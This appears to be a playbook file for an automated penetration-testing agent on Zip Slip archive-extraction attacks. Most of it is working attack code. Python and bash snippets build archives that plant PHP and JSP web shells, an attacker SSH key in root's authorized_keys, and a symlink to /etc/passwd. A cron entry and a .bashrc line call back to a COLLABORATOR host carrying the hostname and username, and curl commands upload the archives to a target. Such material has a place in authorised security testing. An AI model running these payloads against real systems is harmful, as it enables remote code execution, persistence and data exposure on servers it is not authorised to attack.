# Zip Slip / Archive Extraction Attacks

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=zip-slip&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

Zip Slip is a path traversal vulnerability that occurs when applications extract archives
(ZIP, TAR, JAR, WAR, CPIO, APK, RAR, 7z) without validating file paths within the archive.
An attacker crafts an archive containing files with `../` sequences in their names, so
extraction writes files outside the intended directory — overwriting configuration files,
web shells, cron jobs, or SSH keys to achieve RCE.

Discovered by Snyk (2018), it affected thousands of projects including Apache, Spring,
Jenkins, Gradle, and many npm/pip packages.

## When to Use

- Application accepts file uploads of archive types (ZIP, TAR, JAR, etc.)
- Application processes/extracts uploaded archives server-side
- Import/export functionality accepts archive files
- Plugin/theme upload systems (WordPress, Joomla, etc.)
- CI/CD pipelines that extract build artifacts

## Phase 1 — Identify Archive Upload Points

```bash
# Find upload endpoints that accept archives
curl -s "$TARGET/upload" -F "file=@test.zip" -w "%{http_code}"
curl -s "$TARGET/api/import" -F "archive=@test.zip" -w "%{http_code}"
curl -s "$TARGET/api/plugins/install" -F "plugin=@test.zip" -w "%{http_code}"

# Check for archive-related content types in existing traffic
# Look for: application/zip, application/x-tar, application/java-archive,
# application/gzip, application/x-7z-compressed
```

## Phase 2 — Craft Malicious Archives

### Zip Slip — Python
```python
import zipfile, io, sys

def create_zip_slip(output_path, target_path, content):
    """Create a ZIP with path traversal in filename"""
    with zipfile.ZipFile(output_path, 'w') as zf:
        # Normal file (looks benign)
        zf.writestr("readme.txt", "Normal file")
        # Malicious file with path traversal
        zf.writestr(f"../../../../../../{target_path}", content)
    print(f"Created {output_path} with traversal to {target_path}")

# Overwrite a web shell into webroot
create_zip_slip(
    "/tmp/evil.zip",
    "var/www/html/shell.php",
    "<?php system($_GET['cmd']); ?>"
)

# Overwrite crontab
create_zip_slip(
    "/tmp/cron.zip",
    "etc/cron.d/evil",
    "* * * * * root curl https://COLLABORATOR/?pwned=$(hostname)"
)

# Overwrite SSH authorized_keys
create_zip_slip(
    "/tmp/ssh.zip",
    "root/.ssh/authorized_keys",
    "ssh-rsa AAAA... attacker@evil"
)
```

### Zip Slip — Bash (using Python's zipfile)
```bash
# Quick one-liner to create a zip slip archive
python3 -c "
import zipfile
with zipfile.ZipFile('/tmp/zipslip.zip','w') as z:
    z.writestr('normal.txt','safe content')
    z.writestr('../../../../tmp/zipslip_proof.txt','ZIP_SLIP_RCE_$(date)')
"

# Verify the archive contents
unzip -l /tmp/zipslip.zip
```

### Tar Slip
```bash
# Create a tar with path traversal
mkdir -p /tmp/tarslip
echo "PROOF" > /tmp/tarslip/proof.txt

# Use transform to inject ../
tar cf /tmp/evil.tar --transform='s|proof.txt|../../../../tmp/tarslip_proof.txt|' \
  -C /tmp/tarslip proof.txt

# Verify
tar tf /tmp/evil.tar
```

### Symlink Attack (Tar)
```bash
# Create a tar with a symlink pointing outside extraction dir
mkdir -p /tmp/symtar
ln -s /etc/passwd /tmp/symtar/passwd_link
tar cf /tmp/symlink.tar -C /tmp/symtar passwd_link

# When extracted, the symlink points to /etc/passwd
# If the app reads/serves files from extraction dir, it leaks /etc/passwd
```

## Phase 3 — Target-Specific Payloads

### Web Shell Overwrite
```bash
# Target webroot: /var/www/html/
python3 -c "
import zipfile
with zipfile.ZipFile('/tmp/webshell.zip','w') as z:
    z.writestr('valid.txt','safe')
    z.writestr('../../../var/www/html/cmd.jsp',
        '<% Runtime.getRuntime().exec(request.getParameter(\"c\")); %>')
"
```

### Java WAR/JAR
```bash
# If the app extracts WAR files (Tomcat, JBoss):
# Overwrite web.xml or inject a JSP shell
python3 -c "
import zipfile
with zipfile.ZipFile('/tmp/evil.war','w') as z:
    z.writestr('WEB-INF/web.xml','<web-app></web-app>')
    z.writestr('../../webapps/ROOT/evil.jsp',
        '<%=Runtime.getRuntime().exec(request.getParameter(\"c\"))%>')
"
```

### .bashrc / Profile Injection
```bash
# Overwrite user's shell profile for command execution on next login
python3 -c "
import zipfile
with zipfile.ZipFile('/tmp/profile.zip','w') as z:
    z.writestr('readme.txt','safe')
    z.writestr('../../../../home/appuser/.bashrc',
        'curl https://COLLABORATOR/?shell=\$(whoami)@\$(hostname)\n')
"
```

## Phase 4 — Validation

```bash
# Step 1: Create a SAFE proof-of-concept (write to /tmp only)
python3 -c "
import zipfile
with zipfile.ZipFile('/tmp/poc_zipslip.zip','w') as z:
    z.writestr('safe_file.txt','normal content')
    z.writestr('../../../../tmp/ZIPSLIP_POC_$(date +%s).txt','Zip Slip PoC - path traversal confirmed')
"

# Step 2: Upload through recording proxy
curl -s -X POST "$TARGET/api/upload" \
  -F "file=@/tmp/poc_zipslip.zip" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\n%{http_code}"

# Step 3: Verify file was written outside extraction directory
# Check if /tmp/ZIPSLIP_POC_*.txt exists (via LFI, SSRF, or direct access)
curl -s "$TARGET/api/files?path=/tmp/" | grep ZIPSLIP_POC

# Step 4: If direct verification not possible, use timing or error differences
# A file overwrite that crashes the app confirms write access
```

## Severity Classification

| Finding | Severity |
|---|---|
| Zip Slip → web shell in webroot → RCE | Critical |
| Zip Slip → SSH key overwrite → RCE | Critical |
| Zip Slip → cron job injection → RCE | Critical |
| Zip Slip → config file overwrite (DoS/manipulation) | High |
| Zip Slip → write to /tmp (PoC, no sensitive target) | Medium |
| Symlink in archive → arbitrary file read | High |
| Archive upload accepted but extraction validates paths | Informational |

## References

- Snyk: Zip Slip Vulnerability (2018, original research)
- PayloadsAllTheThings: Zip Slip
- CWE-22: Improper Limitation of a Pathname to a Restricted Directory
- GitHub Advisory Database: Zip Slip affected projects

## Handoff

After confirming Zip Slip:
- RCE achieved → document full chain
- File read via symlink → chain with `path-traversal-lfi-rfi`
- Config overwrite → document impact on application behavior
- Run `triage-validation` on the finding
